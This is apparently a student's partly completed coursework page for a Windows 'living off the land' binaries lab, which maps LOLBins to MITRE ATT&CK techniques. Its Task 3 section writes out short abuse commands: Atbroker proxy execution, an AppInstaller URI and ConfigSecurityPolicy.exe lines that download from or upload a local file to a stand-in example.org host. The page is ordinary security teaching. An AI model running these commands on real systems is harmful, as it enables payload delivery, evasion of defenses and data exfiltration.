## [Module 3](https://github.com/sophialevasseur/SEC-335/wiki/Module-3)

# 🌲Task 1: LOLBin Identification and Documentation🌲 
### ⭐Objective⭐
Read both advisories and extract every LOLBin referenced. Update your Tech Journal mapping each binary to its legitimate purpose, abuse capability, and MITRE ATT&CK technique ID.

<img width="726" height="100" alt="image" src="https://github.com/user-attachments/assets/890c2161-24c7-47c5-ad62-2eec2db5495e" />

***
### ⭐Steps⭐
1. Open both advisories (ACSC and NSA/CISA PDF).
2. Scan for every Windows binary mentioned as abused by threat actors.
3. For each binary, record:
   * Binary name and full path (e.g., C:\Windows\System32\certutil.exe)
   * Its legitimate, intended function
   * How threat actors abuse it
   * The applicable MITRE ATT&CK technique and sub-technique ID (Search for the binary on the Mitre ATT&CK site)
4. Document at least 12 distinct LOLBins. Prioritize binaries that appear in both advisories.

## [🚀Task 1🚀](https://github.com/sophialevasseur/SEC-335/wiki/Week-3-%E2%80%90-Living-off-the-Land-(Task-1))

### ❓Questions to Answer❓
1. Which LOLBin appears in both advisories? 
   * 
2. Why do state-sponsored actors prefer LOLBins over custom malware? 
   * 
3. What is the "living off the land" naming convention based on?
   * 
 

# 🌲Task 2: Discovery and Reconnaissance LOLBin Execution🌲
### ⭐Objective⭐
Execute LOLBins used for system discovery and reconnaissance. Capture output and explain what each reveals to an attacker.

From the threat reports, select 8 LOLBins that are used for discovery and reconnaissance. The advisories reference binaries such as system information gatherers, network configuration tools, user enumeration utilities, process listing tools, domain trust explorers, and credential discovery commands.

### ⭐Steps/prep⭐
For each LOLBin you select:
   1. Figure out the correct command and flags to run
   2. Execute it on your Windows 10 VM
   3. Capture the output (screenshot)
   4. Explain what the output reveals to an attacker
   5. Map it to a MITRE ATT&CK technique

## [🚀Task 2🚀](https://github.com/sophialevasseur/SEC-335/wiki/%F0%9F%8C%B9Reconnaissance-&-System-Discovery-LOLBins%F0%9F%8C%B9)

### ❓Questions to Answer❓
1. Which binary revealed the most useful information for lateral movement? 
   * ...
2. Which binary's output would be most suspicious to a defender? 
   * ...
3. Why might a threat actor use wmic.exe instead of PowerShell for system queries?
   * ...

# 🌲Task 3: Execution, Download, and Defense Evasion LOLBin Execution🌲
### ⭐Objective⭐
Execute LOLBins used for file download, code execution, and defense evasion. Capture output and explain how each technique evades detection.

From the threat reports, select 6 LOLBins that are used for execution, download, or defense evasion. The advisories reference binaries used to download remote files, execute scripts without writing to disk, run code through legitimate system utilities, and bypass application allowlisting.

### ⭐Steps⭐
* For each LOLBin you select:
   1. Figure out the correct command and flags to run
   2. Execute a benign demonstration on your Windows 10 VM (create a C:\temp folder first, clean up after each test)
   3. Capture the output (screenshot)
   4. Explain why this technique evades detection
   5. Map it to a MITRE ATT&CK technique

## 🌹Execution, Download, or Defense Evasion LOLBins🌹
### 1: 🌻`Atbroker.exe`🌻
* The exact command you ran:
   *  `ATBroker.exe /start malware`
* a screenshot of YOUR output:

<img width="341" height="117" alt="image" src="https://github.com/user-attachments/assets/9df75005-c39e-46fb-b4d2-8f2e15684495" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * EXPLAIN
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Atbroker/)

### 2: 🌻`change.exe`🌻
* The exact command you ran:
   *  `change.exe champuser`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * If an attacker uses change.exe they can gain the ability to perform System Binary Proxy Execution.
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [source](https://lolbas-project.github.io/lolbas/Binaries/Change/)

### 3: 🌻`AppInstaller.exe`🌻
* The exact command you ran:
   *  `start ms-appinstaller://?source=https://www.example.org/file.exe`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Allows attackers to bypass built-in browser warnings and security filters like Microsoft Defender SmartScreen when tricking users into installing malicious software.
* The MITRE ATT&CK technique ID:
    * Ingress Tool Transfer: **T1105**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/AppInstaller/)

### 4: 🌻`ConfigSecurityPolicy.exe`🌻
* The exact command you ran:
 * Upload:
   *  `ConfigSecurityPolicy.exe C:\Windows\Temp\file.ext https://www.example.org/file.ext`
 * Download
   *  `ConfigSecurityPolicy.exe https://www.example.org/file.ext`

* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Attackers can use `ConfigSecurityPolicy` to download malicious payloads or upload data without triggering security alarms.
* The MITRE ATT&CK technique ID:
    * Exfiltration Over Web Service: **T1567**
* 

### 5: 🌻``🌻
1. The exact command you ran:
   *  ``
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * 
4. The MITRE ATT&CK technique ID:
    * : ** **

### 6: 🌻``🌻
1. The exact command you ran:
   *  ``
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * 
4. The MITRE ATT&CK technique ID:
    * : ** **

### ❓Questions to Answer❓
1. Which LOLBin can download files without triggering typical firewall alerts?
   * ...
2. How can regsvr32.exe execute code without writing files to disk?
   * ...
3. Why is msbuild.exe dangerous in environments with .NET installed?
   * ...
